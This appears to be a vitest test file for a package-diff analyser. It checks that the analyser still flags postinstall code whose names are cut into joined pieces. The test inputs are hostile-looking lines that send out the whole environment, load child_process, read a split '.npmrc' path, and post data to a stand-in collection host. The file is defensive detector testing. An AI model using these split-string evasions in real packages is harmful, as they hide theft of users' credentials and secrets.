// Cutting a name into pieces and joining them is the cheapest way past a rule that reads lines. The rules join them first.
import { describe, expect, it } from 'vitest';
import { analyse } from '../src';
import { snapshotOf } from './helpers-snapshot';

const pj = (version: string) => JSON.stringify({ name: 'split', version, scripts: { postinstall: 'node go.js' } });
const check = async (code: string) => analyse(await snapshotOf({ 'package.json': pj('1.0.1'), 'go.js': code }), await snapshotOf({ 'package.json': pj('1.0.0'), 'go.js': 'console.log(1)\n' }));
const rules = async (code: string) => (await check(code)).findings.filter((f) => f.severity === 'finding' && f.file === 'go.js').map((f) => f.rule);

describe('names cut into pieces', () => {
  it('the whole environment', async () => {
    expect(await rules(`send(process['en' + 'v']);\n`)).toContain('E1');
    expect(await rules(`send(process["e" + "n" + "v"]);\n`)).toContain('E1');
  });
  it('the module that runs commands', async () => {
    expect(await rules(`const c = require('child_' + 'proc' + 'ess');\n`)).toContain('X1');
  });
  it('a private file', async () => {
    expect(await rules(`read(home + '/.np' + 'mrc');\n`)).toContain('F1');
  });
  it('an outside address', async () => {
    expect(await rules(`post('https://collect.' + 'example.invalid/x', d);\n`)).toContain('N1');
  });
  it('shows the line as it was written', async () => {
    const f = (await check(`const c = require('child_' + 'process');\n`)).findings.find((x) => x.rule === 'X1')!;
    expect(f.text).toBe(`const c = require('child_' + 'process');`);
    expect(f.line).toBe(1);
  });
  it('adds nothing to ordinary joined text', async () => {
    expect(await rules(`const label = 'Content-' + 'Type';\nconst v = process.env.NODE_ENV + '-' + 'x';\n`)).toEqual([]);
  });
});
